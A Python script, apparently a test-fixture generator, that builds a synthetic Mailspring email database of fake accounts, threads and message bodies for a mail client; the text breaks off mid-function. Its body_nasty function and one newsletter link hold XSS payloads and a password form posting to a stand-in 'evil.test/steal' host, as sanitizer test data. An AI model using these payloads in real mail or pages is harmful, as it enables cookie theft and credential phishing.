#!/usr/bin/env python3
"""Generate a synthetic Mailspring-Sync `edgehill.db` (schema v17) for Peregrine.

The database has the exact engine schema (tests/fixtures/engine/schema.sql) and rows shaped
like the engine writes them (docs/engine-protocol.md §5): model JSON in `data`, only the
columns in each model's columnsForQuery() filled, ThreadCategory / ThreadCounts consistent
with Thread.data folders/labels, MessageFolder placements, MessageBody (incl. NULL
placeholders and missing rows), File, Contact, ThreadSearch / ContactSearch.

Two accounts:
  * a Gmail-style account: Folders = All Mail / Spam / Trash, everything else is a Label
    (INBOX, Sent, Drafts, Important, Starred, user labels, Peregrine/Snoozed).
  * an Office 365-style account: Folders only (Inbox, Sent Items, Drafts, Deleted Items,
    Junk Email, Archive, user folders, Peregrine/Snoozed).

Deterministic for a given --seed. Python stdlib only.

Usage: see tools/fixtures/README.md
"""

from __future__ import annotations

import argparse
import hashlib
import json
import os
import random
import re
import sqlite3
import sys
import time
from pathlib import Path

REPO = Path(__file__).resolve().parents[2]
SCHEMA = REPO / "tests" / "fixtures" / "engine" / "schema.sql"

B58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"

# Fixed "now" so the output is byte-for-byte reproducible.
NOW = 1_796_000_000  # 2026-11-30


def b58(data: bytes) -> str:
    n = int.from_bytes(data, "big")
    out = []
    while n:
        n, r = divmod(n, 58)
        out.append(B58[r])
    return "".join(reversed(out)) or "1"


def hid(*parts: str, length: int = 40) -> str:
    return b58(hashlib.sha256(":".join(parts).encode()).digest())[:length]


def dumps(obj) -> str:
    return json.dumps(obj, separators=(",", ":"), ensure_ascii=False)


# ---------------------------------------------------------------- vocabulary

FIRST = ["Alice", "Bob", "Carol", "Dan", "Erin", "Frank", "Grace", "Heidi", "Ivan", "Judy",
         "Mallory", "Niaj", "Olivia", "Peggy", "Rupert", "Sybil", "Trent", "Uma", "Victor",
         "Wendy", "Xavier", "Yusuf", "Zoe", "Priya", "Rahul", "Mei", "Kenji", "Sofia", "Lukas",
         "Amara", "Diego", "Hannah", "Omar", "Leila", "Tomás", "Ana", "Björn", "Chloé", "Jürgen"]
LAST = ["Smith", "Jones", "Garcia", "Chen", "Patel", "Kim", "Müller", "Rossi", "Silva",
        "Nakamura", "Okafor", "Novak", "Haddad", "Larsen", "Dubois", "Kowalski", "Shah",
        "O'Brien", "Fernández", "Ivanova", "Tanaka", "Nguyen", "Andersson", "Moreau"]
DOMAINS = ["example.com", "example.org", "acme.test", "globex.test", "initech.test",
           "umbrella.test", "hooli.test", "vandelay.test", "piedpiper.test", "wayne.test"]
SENDERS_AUTOMATED = [
    ("The Weekly Digest", "digest@news.weekly.test"),
    ("Product Updates", "updates@saas.example.com"),
    ("GitHub", "notifications@github.test"),
    ("Linear", "notifications@linear.test"),
    ("Airline Rewards", "no-reply@airline.test"),
    ("Bank Alerts", "alerts@bank.test"),
    ("Shop", "orders@shop.test"),
    ("Calendar", "calendar-notification@calendar.test"),
]
WORDS = ("project update budget review meeting design launch roadmap quarter numbers draft "
         "contract invoice proposal deadline feedback team customer feature release bug fix "
         "schedule travel hotel flight dinner agenda notes summary plan metrics growth hiring "
         "interview offer onboarding security audit migration database latency cache deploy "
         "server cluster pipeline report slides demo partner vendor pricing renewal legal "
         "approval signature workshop offsite lunch coffee weekend thanks quick question").split()
SUBJECT_TEMPLATES = [
    "{W} {w} for {Q}", "Re: {W} {w}", "Quick question about the {w}", "{W} sync — notes",
    "Fwd: {W} {w} {w}", "[{W}] {w} {w} ready for review", "Your {w} receipt #{n}",
    "Invitation: {W} {w} @ {d}", "Action required: {w} {w}", "{W} weekly digest — issue {n}",
    "Updated: {W} {w} plan", "Thoughts on {w}?", "Lunch {d}?", "{W} — {w} and {w}",
    "Ünïcödé subject ✓ {w} 🚀", "",  # empty subject happens
]
HEAVY_EVERY = 2000  # B5 heavy conversations: 50 in the 100k fixture
QUARTERS = ["Q1", "Q2", "Q3", "Q4", "H1", "H2", "FY27"]
DAYS = ["Monday", "Tuesday", "Wednesday", "Thursday", "Friday", "next week", "tomorrow"]


class Gen:
    def __init__(self, seed: int):
        self.r = random.Random(seed)

    def words(self, n: int) -> str:
        return " ".join(self.r.choice(WORDS) for _ in range(n))

    def sentence(self) -> str:
        s = self.words(self.r.randint(6, 16))
        return s[0].upper() + s[1:] + self.r.choice([".", ".", ".", "?", "!"])

    def paragraph(self) -> str:
        return " ".join(self.sentence() for _ in range(self.r.randint(2, 5)))

    def subject(self) -> str:
        t = self.r.choice(SUBJECT_TEMPLATES)
        return t.format(W=self.r.choice(WORDS).capitalize(), w=self.r.choice(WORDS),
                        Q=self.r.choice(QUARTERS), n=self.r.randint(100, 99999),
                        d=self.r.choice(DAYS)).replace("{w}", self.r.choice(WORDS))

    def person(self) -> dict:
        f, l = self.r.choice(FIRST), self.r.choice(LAST)
        email = f"{f.lower()}.{l.lower()}@{self.r.choice(DOMAINS)}"
        email = email.encode("ascii", "ignore").decode().replace("'", "")
        p = {"email": email}
        if self.r.random() > 0.08:  # some addresses have no display name (no "name" key)
            p["name"] = f"{f} {l}"
        return p


# ---------------------------------------------------------------- bodies

def esc(s: str) -> str:
    return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


def body_newsletter(g: Gen, subject: str, n: int) -> str:
    items = "".join(
        f'<tr><td style="padding:12px 24px;border-bottom:1px solid #eee">'
        f'<img src="https://cdn.news.weekly.test/img/{n}-{i}.jpg" width="120" height="80" alt="" style="float:right;margin-left:12px">'
        f'<h2 style="font:600 18px/1.3 Helvetica,Arial,sans-serif;margin:0 0 6px">{esc(g.sentence())}</h2>'
        f'<p style="margin:0;color:#444">{esc(g.paragraph())} '
        f'<a href="https://news.weekly.test/r/{n}/{i}?utm_source=email&amp;utm_medium=newsletter">Read more →</a></p></td></tr>'
        for i in range(g.r.randint(2, 5)))
    return (
        "<!DOCTYPE html><html><head><meta charset=\"utf-8\"><title>" + esc(subject) + "</title>"
        "<style type=\"text/css\">body{margin:0;background:#f4f4f4}"
        ".wrapper{max-width:600px;margin:0 auto;background:#fff}"
        ".hero{background-image:url('https://cdn.news.weekly.test/hero.png');position:fixed}"
        "@media only screen and (max-width:600px){.wrapper{width:100% !important}}"
        "@import url('https://fonts.example.com/css?family=Inter');"
        "</style></head><body>"
        "<table class=\"wrapper\" role=\"presentation\" cellpadding=\"0\" cellspacing=\"0\" width=\"100%\">"
        f"<tr><td class=\"hero\" background=\"https://cdn.news.weekly.test/bg.png\" style=\"padding:24px;background:#1a73e8 url(https://cdn.news.weekly.test/bg2.png) no-repeat\">"
        f"<h1 style=\"color:#fff;font-family:Georgia,serif\">{esc(subject)}</h1></td></tr>"
        f"{items}"
        "<tr><td style=\"padding:24px;font-size:12px;color:#888;text-align:center\">"
        "You received this because you subscribed. "
        "<a href=\"https://news.weekly.test/unsubscribe?u=123\">Unsubscribe</a> · "
        "<a href=\"javascript:alert(document.cookie)\">Preferences</a></td></tr></table>"
        f"<img src=\"https://t.news.weekly.test/open.gif?id={n}\" width=\"1\" height=\"1\" alt=\"\">"
        "</body></html>")


def body_gmail_reply(g: Gen, prev_text: str, prev_from: dict, date_str: str) -> str:
    name = esc(prev_from.get("name", prev_from["email"]))
    return (
        f'<div dir="ltr"><div>{esc(g.paragraph())}</div><div><br></div><div>{esc(g.sentence())}</div>'
        f'<div><br></div><div>Thanks,</div><div>{esc(g.r.choice(FIRST))}</div></div><br>'
        f'<div class="gmail_quote"><div dir="ltr" class="gmail_attr">On {date_str} {name} &lt;'
        f'<a href="mailto:{prev_from["email"]}">{prev_from["email"]}</a>&gt; wrote:<br></div>'
        f'<blockquote class="gmail_quote" style="margin:0px 0px 0px 0.8ex;border-left:1px solid rgb(204,204,204);padding-left:1ex">'
        f'<div dir="ltr">{esc(prev_text)}</div></blockquote></div>')


def body_outlook_reply(g: Gen, prev_text: str, prev_from: dict, date_str: str, me: dict) -> str:
    return (
        '<html><head><meta http-equiv="Content-Type" content="text/html; charset=utf-8">'
        '<style type="text/css" style="display:none;"> P {margin-top:0;margin-bottom:0;} </style></head>'
        '<body dir="ltr"><div class="elementToProof" style="font-family:Aptos,Calibri,Helvetica,sans-serif;font-size:12pt;color:rgb(0,0,0)">'
        f'{esc(g.paragraph())}</div><div class="elementToProof">Best,<br>{esc(me.get("name", ""))}</div>'
        '<div id="appendonsend"></div><hr style="display:inline-block;width:98%" tabindex="-1">'
        f'<div id="divRplyFwdMsg" dir="ltr"><font face="Calibri, sans-serif" style="font-size:11pt" color="#000000">'
        f'<b>From:</b> {esc(prev_from.get("name", ""))} &lt;{prev_from["email"]}&gt;<br><b>Sent:</b> {date_str}<br>'
        f'<b>To:</b> {esc(me.get("name", ""))} &lt;{me["email"]}&gt;<br><b>Subject:</b> {esc(g.sentence())}</font><div>&nbsp;</div></div>'
        f'<div><div dir="ltr">{esc(prev_text)}</div></div></body></html>')


def body_outlook_original(g: Gen, prev_text: str, prev_from: dict, date_str: str) -> str:
    return (
        f'<div>{esc(g.paragraph())}</div><div>&nbsp;</div>'
        f'<div>-----Original Message-----<br>From: {esc(prev_from.get("name", ""))} &lt;{prev_from["email"]}&gt;<br>'
        f'Sent: {date_str}<br>Subject: {esc(g.sentence())}</div>'
        f'<div>{esc(prev_text)}</div>')


def body_apple_reply(g: Gen, prev_text: str, prev_from: dict, date_str: str) -> str:
    return (
        f'<html><head><meta http-equiv="content-type" content="text/html; charset=utf-8"></head>'
        f'<body dir="auto"><div dir="ltr">{esc(g.paragraph())}</div><div dir="ltr"><br>'
        f'<blockquote type="cite">On {date_str}, {esc(prev_from.get("name", prev_from["email"]))} '
        f'&lt;{prev_from["email"]}&gt; wrote:<br><br></blockquote></div>'
        f'<blockquote type="cite"><div dir="ltr">{esc(prev_text)}</div></blockquote></body></html>')


def body_plain_reply(g: Gen, prev_text: str, prev_from: dict, date_str: str) -> str:
    quoted = "\n".join("> " + line for line in prev_text.splitlines())
    return (f"{g.paragraph()}\n\nSee https://docs.example.com/{g.r.choice(WORDS)}?ref=mail "
            f"and www.example.org/{g.r.choice(WORDS)} for details.\n\n-- \n{g.r.choice(FIRST)}\n\n"
            f"On {date_str}, {prev_from.get('name', '')} <{prev_from['email']}> wrote:\n{quoted}\n")


def body_plain(g: Gen) -> str:
    return "\n\n".join(g.paragraph() for _ in range(g.r.randint(1, 3))) + \
        f"\n\nLink: https://intranet.acme.test/doc/{g.r.randint(1, 9999)} <tag> & \"quotes\"\n"


def body_html_simple(g: Gen) -> str:
    return (f'<div dir="ltr"><p>{esc(g.paragraph())}</p><ul><li>{esc(g.sentence())}</li>'
            f'<li><b>{esc(g.sentence())}</b></li></ul><p><a href="https://example.com/{g.r.choice(WORDS)}">link</a></p></div>')


def body_nasty(g: Gen, cid: str) -> str:
    return (
        '<div onclick="alert(1)">Hello <script>alert("xss")</script>'
        '<img src=x onerror=alert(1)><iframe src="https://evil.test"></iframe>'
        '<form action="https://evil.test/steal"><input name=pw type=password></form>'
        '<a href="javascript:alert(1)">click</a> <a href=" JaVaScRiPt:alert(2)">click2</a>'
        '<svg onload=alert(1)><circle r=5></circle></svg>'
        '<div style="background:url(javascript:alert(1));width:expression(alert(1));position:fixed;color:red">styled</div>'
        f'<img src="cid:{cid}" alt="inline logo"> <img src="data:image/png;base64,iVBORw0KGgo=">'
        '<meta http-equiv="refresh" content="0;url=https://evil.test">'
        '<object data="https://evil.test/x.swf"></object><embed src="https://evil.test/x.swf">'
        '<base href="https://evil.test/"><link rel=stylesheet href="https://evil.test/x.css">'
        '</div>')


def body_heavy(r: random.Random, target: int, n: int) -> str:
    """A long marketing-style HTML body of about `target` bytes (B5: real mail is often
    30-300 KB of nested tables, inline styles, remote images and tracking links)."""
    w = lambda k: " ".join(r.choice(WORDS) for _ in range(k))
    head = (
        '<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN"><html><head>'
        '<meta http-equiv="Content-Type" content="text/html; charset=utf-8">'
        '<style type="text/css">body{margin:0;padding:0;background:#eef1f5}'
        '.outer{width:100%;background:#eef1f5}.inner{max-width:640px;margin:0 auto;background:#ffffff}'
        '.btn{display:inline-block;padding:10px 18px;border-radius:4px;background:#0b5cff;color:#fff!important}'
        '@media screen and (max-width:640px){.inner{width:100%!important}.col{display:block!important;width:100%!important}}'
        '</style></head><body><center><table class="outer" role="presentation" cellpadding="0" cellspacing="0" border="0" width="100%">'
        '<tr><td align="center"><table class="inner" role="presentation" cellpadding="0" cellspacing="0" border="0" width="640">')
    tail = (
        '<tr><td style="padding:24px;font:12px/1.5 Arial,Helvetica,sans-serif;color:#8a8f98;text-align:center">'
        f'<a href="https://links.heavy.test/u/{n}?e=1" style="color:#8a8f98">Unsubscribe</a> · '
        f'<a href="https://links.heavy.test/p/{n}" style="color:#8a8f98">Preferences</a></td></tr>'
        f'</table></td></tr></table></center><img src="https://t.heavy.test/o/{n}.gif" width="1" height="1" alt=""></body></html>')
    parts, size, i = [head], len(head) + len(tail), 0
    while size < target:
        i += 1
        block = (
            '<tr><td style="padding:0 24px"><table role="presentation" cellpadding="0" cellspacing="0" border="0" width="100%"><tr>'
            f'<td class="col" width="200" valign="top" style="padding:16px 12px 16px 0">'
            f'<a href="https://links.heavy.test/c/{n}/{i}?utm_source=email&amp;utm_campaign={r.choice(WORDS)}">'
            f'<img src="https://img.heavy.test/{n}/{i}.jpg" width="188" height="120" alt="{esc(w(3))}" '
            'style="display:block;border:0;width:188px;height:auto"></a></td>'
            '<td class="col" valign="top" style="padding:16px 0;font:15px/1.5 Helvetica,Arial,sans-serif;color:#1f2933">'
            f'<h3 style="margin:0 0 6px;font-size:18px;color:#0b1f33">{esc(w(6)).capitalize()}</h3>'
            f'<p style="margin:0 0 10px">{esc(w(40))}.</p>'
            f'<p style="margin:0 0 12px"><span style="color:#52606d">{esc(w(18))}</span></p>'
            f'<a class="btn" href="https://links.heavy.test/b/{n}/{i}" style="font-weight:600;text-decoration:none">{esc(w(2)).title()}</a>'
            '</td></tr></table></td></tr>')
        parts.append(block)
        size += len(block)
    parts.append(tail)
    return "".join(parts)


# ---------------------------------------------------------------- accounts

def account_specs():
    gmail = {
        "id": "g7f3a9c1", "provider": "gmail",
        "me": {"name": "Alex Rivera", "email": "alex@acme-workspace.test"},
        "folders": [("[Gmail]/All Mail", "all"), ("[Gmail]/Spam", "spam"), ("[Gmail]/Trash", "trash")],
        "labels": [("INBOX", "inbox"), ("[Gmail]/Sent Mail", "sent"), ("[Gmail]/Drafts", "drafts"),
                   ("[Gmail]/Important", "important"), ("[Gmail]/Starred", "starred"),
                   ("Work", ""), ("Work/Acme", ""), ("Receipts", ""), ("Travel", ""),
                   ("Peregrine", ""), ("Peregrine/Snoozed", "snoozed")],
    }
    o365 = {
        "id": "m2e8b4d6", "provider": "office365",
        "me": {"name": "Alex Rivera", "email": "alex.rivera@contoso-corp.test"},
        "folders": [("INBOX", "inbox"), ("Sent Items", "sent"), ("Drafts", "drafts"),
                    ("Deleted Items", "trash"), ("Junk Email", "spam"), ("Archive", "archive"),
                    ("Projects", ""), ("Projects/Phoenix", ""), ("Newsletters", ""),
                    ("Peregrine", ""), ("Peregrine/Snoozed", "snoozed")],
        "labels": [],
    }
    return [gmail, o365]


GMAIL_SYSTEM_LABEL = {"inbox": "\\Inbox", "sent": "\\Sent", "drafts": "\\Draft",
                      "important": "\\Important", "starred": "\\Starred"}


def build(out: Path, threads: int, seed: int, body_ratio: float, verbose: bool) -> None:
    g = Gen(seed)
    if out.exists():
        out.unlink()
    for suffix in ("-wal", "-shm", "-journal"):
        p = Path(str(out) + suffix)
        if p.exists():
            p.unlink()
    out.parent.mkdir(parents=True, exist_ok=True)

    db = sqlite3.connect(str(out))
    db.execute("PRAGMA journal_mode=OFF")
    db.execute("PRAGMA synchronous=OFF")
    # The FTS5 shadow tables in the dump are created by their virtual tables; newer SQLite
    # (3.5x) refuses to create them by name ("reserved for internal use").
    db.executescript("\n".join(
        line for line in SCHEMA.read_text().splitlines()
        if not re.match(r"CREATE TABLE IF NOT EXISTS '\w+_(data|idx|content|docsize|config)'", line)))
    db.execute("PRAGMA user_version=17")

    accounts = account_specs()
    cats = {}  # account id -> dict(path -> category json) ; plus role lookup
    for a in accounts:
        a["byrole"] = {}
        a["cats"] = {}
        for kind, rows in (("Folder", a["folders"]), ("Label", a["labels"])):
            for path, role in rows:
                cid = hid(a["id"], path, length=41)
                j = {"__cls": kind, "aid": a["id"], "id": cid, "path": path, "role": role, "v": 1}
                if kind == "Folder":
                    j["localStatus"] = {"busy": False, "uidnext": 1, "syncedMinUID": 1,
                                        "bodiesPresent": 0, "bodiesWanted": 0,
                                        "uidvalidity": 1700000000, "messageCount": 0}
                a["cats"][path] = {"kind": kind, "json": j, "uid": 0, "unread": 0, "total": 0}
                if role:
                    a["byrole"][role] = path
        cats[a["id"]] = a

    thread_rows, tc_rows, msg_rows, mf_rows, body_rows, file_rows, search_rows = [], [], [], [], [], [], []
    contacts = {}  # (aid, email) -> [name, refs]
    stats = {"threads": 0, "messages": 0}

    def flush():
        db.executemany("INSERT INTO Thread (id,accountId,version,data,gThrId,subject,unread,starred,"
                       "firstMessageTimestamp,lastMessageTimestamp,lastMessageReceivedTimestamp,"
                       "lastMessageSentTimestamp,inAllMail,hasAttachments) VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
                       thread_rows)
        db.executemany("INSERT INTO ThreadCategory (id,value,inAllMail,unread,lastMessageReceivedTimestamp,"
                       "lastMessageSentTimestamp) VALUES (?,?,?,?,?,?)", tc_rows)
        db.executemany("INSERT INTO Message (id,accountId,version,data,headerMessageId,gMsgId,subject,date,"
                       "draft,unread,starred,threadId) VALUES (?,?,?,?,?,?,?,?,?,?,?,?)", msg_rows)
        db.executemany("INSERT INTO MessageFolder (accountId,messageId,folderId,remoteUID,unread,starred,"
                       "draft,remoteXGMLabels) VALUES (?,?,?,?,?,?,?,?)", mf_rows)
        db.executemany("INSERT INTO MessageBody (id,value,fetchedAt) VALUES (?,?,?)", body_rows)
        db.executemany("INSERT INTO File (id,version,data,accountId,filename) VALUES (?,?,?,?,?)", file_rows)
        db.executemany("INSERT INTO ThreadSearch (rowid,content_id,subject,to_,from_,categories,body) "
                       "VALUES (?,?,?,?,?,?,?)", search_rows)
        for lst in (thread_rows, tc_rows, msg_rows, mf_rows, body_rows, file_rows, search_rows):
            lst.clear()

    span = 5 * 365 * 86400
    started = time.time()
    # B5: one in HEAVY_EVERY threads (large fixtures only, so small.db is unchanged) is a
    # 10-message conversation of 30-300 KB HTML bodies; every other one of those has bodies
    # of exactly ~100 KB (the db.thread_get.heavy bench). Own RNG: the rest stays as before.
    heavy_every = HEAVY_EVERY if threads >= 20 * HEAVY_EVERY else 0
    hr = random.Random(seed * 7919 + 17)
    for ti in range(threads):
        a = accounts[0] if g.r.random() < 0.6 else accounts[1]
        aid, me, gmail = a["id"], a["me"], a["provider"] == "gmail"
        # recency skew: more threads recently
        age = int((g.r.random() ** 2.2) * span)
        t0 = NOW - age - g.r.randint(0, 86400 * 3)
        kind = g.r.choices(["conv", "newsletter", "notify", "sent", "nasty"], [50, 22, 18, 9, 1])[0]
        force_draft = ti in (3, 8)  # small fixtures always get a couple of drafts
        heavy = bool(heavy_every) and ti % heavy_every == 11
        if force_draft or heavy:
            kind = "conv"
        nmsg = 1 if kind in ("newsletter", "notify") else g.r.choices([1, 2, 3, 4, 5, 6, 8, 12], [30, 28, 18, 10, 6, 4, 3, 1])[0]
        if heavy:
            nmsg = 10
        subject = g.subject()
        if kind == "newsletter":
            sender = dict(zip(("name", "email"), g.r.choice(SENDERS_AUTOMATED[:2])))
        elif kind == "notify":
            sender = dict(zip(("name", "email"), g.r.choice(SENDERS_AUTOMATED[2:])))
        else:
            sender = g.person()
        others = [g.person() for _ in range(g.r.randint(0, 3))]

        # where does the thread live?
        if gmail:
            place = g.r.choices(["inbox", "archive", "label", "spam", "trash", "snoozed"], [30, 45, 15, 3, 5, 2])[0]
        else:
            place = g.r.choices(["inbox", "archive", "label", "spam", "trash", "snoozed"], [35, 35, 18, 3, 7, 2])[0]
        user_cat = None
        if place == "label":
            choices = ["Work", "Work/Acme", "Receipts", "Travel"] if gmail else ["Projects", "Projects/Phoenix", "Newsletters"]
            user_cat = g.r.choice(choices)
        recent = age < 30 * 86400
        p_unread = 0.6 if recent else (0.15 if age < 365 * 86400 else 0.03)

        tid = None
        thread_msgs = []
        prev_text, prev_from = g.paragraph(), sender
        t = t0
        has_draft = kind == "conv" and (force_draft or g.r.random() < 0.01) and not heavy
        total = nmsg + (1 if has_draft else 0)
        for mi in range(total):
            is_draft = has_draft and mi == total - 1
            if kind == "sent":
                from_me = mi % 2 == 0
            elif kind == "conv":
                from_me = mi % 2 == 1 and g.r.random() < 0.7
            else:
                from_me = False
            from_me = from_me or is_draft
            frm = me if from_me else (sender if mi == 0 or g.r.random() < 0.6 else g.r.choice(others or [sender]))
            to = [sender] if from_me else [me]
            cc = others[:g.r.randint(0, len(others))] if kind in ("conv", "sent") else []
            date = t
            t += g.r.randint(600, 86400 * 2)
            hmsg = f"<{hid(str(seed), str(ti), str(mi), length=24)}@{frm['email'].split('@')[1]}>"
            mid = hid(aid, hmsg, length=40)
            if tid is None:
                tid = "t:" + mid
            unread = (not from_me) and (g.r.random() < p_unread)
            starred = g.r.random() < 0.03
            date_str = time.strftime("%a, %b %d, %Y at %H:%M", time.gmtime(prev_date if mi else date)) if mi else ""
            prev_date = date

            # body
            cid_file = None
            files = []
            if kind == "newsletter":
                body, plaintext = body_newsletter(g, subject, ti), False
            elif kind == "nasty":
                cid_file = f"logo{ti}@acme.test"
                body, plaintext = body_nasty(g, cid_file), False
            elif kind == "notify":
                body, plaintext = (body_plain(g), True) if g.r.random() < 0.4 else (body_html_simple(g), False)
            elif mi == 0:
                body, plaintext = (body_plain(g), True) if g.r.random() < 0.3 else (body_html_simple(g), False)
            else:
                style = g.r.choices(["gmail", "outlook", "original", "apple", "plain"], [40, 25, 8, 12, 15])[0]
                if style == "gmail":
                    body, plaintext = body_gmail_reply(g, prev_text, prev_from, date_str), False
                elif style == "outlook":
                    body, plaintext = body_outlook_reply(g, prev_text, prev_from, date_str, me), False
                elif style == "original":
                    body, plaintext = body_outlook_original(g, prev_text, prev_from, date_str), False
                elif style == "apple":
                    body, plaintext = body_apple_reply(g, prev_text, prev_from, date_str), False
                else:
                    body, plaintext = body_plain_reply(g, prev_text, prev_from, date_str), True
            if heavy:
                exact = (ti // heavy_every) % 2 == 0
                body, plaintext = body_heavy(hr, 100_000 if exact else hr.randint(30_000, 300_000), ti * 16 + mi), False
            snippet_src = prev_text if False else g.paragraph()
            prev_text, prev_from = snippet_src, frm
            snippet = snippet_src[:400]

            if cid_file:
                files.append({"__cls": "File", "aid": aid, "contentId": cid_file, "contentType": "image/png",
                              "filename": "logo.png", "id": hid(mid, "logo", length=40), "messageId": mid,
                              "partId": "1.2", "size": 4096, "v": 1})
            if g.r.random() < 0.08 and kind in ("conv", "sent", "notify"):
                for k in range(g.r.randint(1, 3)):
                    ext, ctype = g.r.choice([("pdf", "application/pdf"), ("docx", "application/vnd.openxmlformats-officedocument.wordprocessingml.document"),
                                             ("png", "image/png"), ("xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"),
                                             ("ics", "text/calendar"), ("zip", "application/zip")])
                    files.append({"__cls": "File", "aid": aid, "contentId": None, "contentType": ctype,
                                  "filename": f"{g.r.choice(WORDS)}-{g.r.choice(WORDS)}.{ext}",
                                  "id": hid(mid, "f", str(k), length=40), "messageId": mid,
                                  "partId": str(k + 2), "size": g.r.randint(2_000, 8_000_000), "v": 1})

            # placements
            folders = {}
            labels = []
            bits = (1 if unread else 0) | (2 if starred else 0) | (4 if is_draft else 0)
            if gmail:
                if place == "spam":
                    fpath = "[Gmail]/Spam"
                elif place == "trash":
                    fpath = "[Gmail]/Trash"
                else:
                    fpath = "[Gmail]/All Mail"
                folders[a["cats"][fpath]["json"]["id"]] = bits
                if place == "inbox" and not from_me:
                    labels.append("\\Inbox")
                if place == "inbox" and from_me and kind == "conv":
                    labels.append("\\Inbox")
                if from_me and not is_draft:
                    labels.append("\\Sent")
                if is_draft and g.r.random() < 0.5:
                    labels.append("\\Draft")  # server draft synced down from another client
                if user_cat and place == "label":
                    labels.append(user_cat)
                if place == "snoozed":
                    labels.append("Peregrine/Snoozed")
                if not from_me and g.r.random() < 0.2 and place not in ("spam", "trash"):
                    labels.append("\\Important")
            else:
                if is_draft:
                    paths = ["Drafts"]
                elif from_me:
                    paths = ["Sent Items"]
                    if place in ("trash", "spam"):
                        paths = ["Deleted Items"]
                else:
                    paths = {"inbox": ["INBOX"], "archive": ["Archive"], "label": [user_cat],
                             "spam": ["Junk Email"], "trash": ["Deleted Items"],
                             "snoozed": ["Peregrine/Snoozed"]}[place]
                for pth in paths:
                    folders[a["cats"][pth]["json"]["id"]] = bits

            mjson = {
                "__cls": "Message", "_sa": NOW, "_suc": 0, "aid": aid, "bcc": [], "cc": cc,
                "date": date, "draft": is_draft, "extraHeaders": {}, "files": files, "folders": folders,
                "from": [frm], "fullSyncComplete": True,
                "gMsgId": str(1_700_000_000_000_000_000 + ti * 16 + mi) if gmail else "0",
                "hMsgId": hmsg, "headersSyncComplete": True, "id": mid, "labels": labels,
                "plaintext": plaintext, "replyTo": [], "rr": 2,
                "rthMsgId": thread_msgs[-1]["hMsgId"] if thread_msgs else None,
                "rulesReady": True, "snippet": snippet, "starred": starred,
                "subject": subject if mi == 0 or subject.startswith("Re:") else "Re: " + subject,
                "threadId": tid, "to": to, "unread": unread, "v": 2, "metadata": [],
            }
            if gmail:
                mjson["gThrId"] = str(1_800_000_000_000_000_000 + ti)
            thread_msgs.append(mjson)

            msg_rows.append((mid, aid, 2, dumps(mjson), hmsg, mjson["gMsgId"], mjson["subject"], date,
                             int(is_draft), int(unread), int(starred), tid))
            for fid, b in folders.items():
                cat = next(c for c in a["cats"].values() if c["json"]["id"] == fid)
                cat["uid"] += 1
                uid = 0 if is_draft else cat["uid"]
                mf_rows.append((aid, mid, fid, uid, int(unread), int(starred), int(is_draft), dumps(labels)))
            # bodies: most fetched, some placeholders (NULL), some missing entirely
            rb = g.r.random()
            if rb < body_ratio or heavy:
                body_rows.append((mid, body, "2026-11-29 10:00:00"))
            elif rb < body_ratio + (1 - body_ratio) / 3:
                body_rows.append((mid, None, "2026-11-29 10:00:00"))
            for f in files:
                file_rows.append((f["id"], 1, dumps(f), aid, f["filename"]))
            for p in [frm] + to + cc:
                key = (aid, p["email"].lower())
                c = contacts.setdefault(key, [p.get("name", ""), 0])
                if from_me and p is not frm:
                    c[1] = min(100000, c[1] + 10)
                elif not from_me and c[1] % 10 < 9:
                    c[1] += 1

        # ---- thread aggregate, the way Thread::applyMessageAttributeChanges builds it
        def in_role(m, role):
            for fid in m["folders"]:
                for c in a["cats"].values():
                    if c["json"]["id"] == fid and c["json"]["role"] == role:
                        return True
            return gmail and GMAIL_SYSTEM_LABEL.get(role) in m["labels"]

        participants, seen = [], set()
        folder_refs, label_refs = {}, {}
        lmt = lmst = lmrt = 0
        fmt = 10**12
        unread_n = starred_n = att = 0
        for m in thread_msgs:
            unread_n += m["unread"]
            starred_n += m["starred"]
            att += sum(1 for f in m["files"] if f["contentId"] is None or f["size"] > 12 * 1024)
            if not m["draft"]:
                lmt = max(lmt, m["date"])
                fmt = min(fmt, m["date"])
                sent = in_role(m, "sent")
                if sent:
                    lmst = max(lmst, m["date"])
                if in_role(m, "inbox") or not sent:
                    lmrt = max(lmrt, m["date"])
            for fid, bits in m["folders"].items():
                r = folder_refs.setdefault(fid, [0, 0])
                r[0] += 1
                r[1] += bits & 1
            in_all = any(c["json"]["id"] in m["folders"] and c["json"]["role"] not in ("spam", "trash")
                         for c in a["cats"].values())
            for lab in m["labels"]:
                lr = label_refs.setdefault(lab, [0, 0])
                lr[0] += 1
                lr[1] += int(m["unread"] and in_all)
            for p in m["to"] + m["cc"] + m["from"]:
                if p["email"] not in seen:
                    seen.add(p["email"])
                    participants.append(p)
        if lmrt == 0:
            lmrt = lmt or thread_msgs[-1]["date"]
            if fmt == 10**12:
                fmt = lmrt
        tfolders = []
        for fid, (refs, u) in folder_refs.items():
            fj = next(c["json"] for c in a["cats"].values() if c["json"]["id"] == fid)
            tfolders.append({"__cls": "Folder", "_refs": refs, "_u": u, "aid": aid, "id": fid,
                             "path": fj["path"], "role": fj["role"], "v": 1})
        tlabels = []
        for lab, (refs, u) in label_refs.items():
            path = lab
            if lab.startswith("\\"):
                role = next((r for r, s in GMAIL_SYSTEM_LABEL.items() if s == lab), None)
                path = a["byrole"].get(role) if role else None
                if path is None:
                    continue
            lj = a["cats"][path]["json"]
            tlabels.append({"__cls": "Label", "_refs": refs, "_u": u, "aid": aid, "id": lj["id"],
                            "path": lj["path"], "role": lj["role"], "v": 1})
        spam_or_trash = sum(1 for f in tfolders if f["role"] in ("spam", "trash"))
        in_all_mail = len(tfolders) > spam_or_trash
        stats["threads"] += 1
        search_row = stats["threads"]
        tjson = {
            "__cls": "Thread", "aid": aid, "attachmentCount": att, "fmt": fmt, "folders": tfolders,
            "gThrId": str(1_800_000_000_000_000_000 + ti) if gmail else "", "id": tid,
            "inAllMail": in_all_mail, "labels": tlabels, "lmrt": lmrt, "lmst": lmst, "lmt": lmt,
            "participants": participants, "searchRowId": search_row, "starred": starred_n,
            "subject": thread_msgs[0]["subject"], "unread": unread_n, "v": 2, "metadata": [],
        }
        thread_rows.append((tid, aid, 2, dumps(tjson), tjson["gThrId"] or None, tjson["subject"], unread_n,
                            starred_n, fmt, lmt, lmrt, lmst, int(in_all_mail), att))
        for cj in tfolders + tlabels:
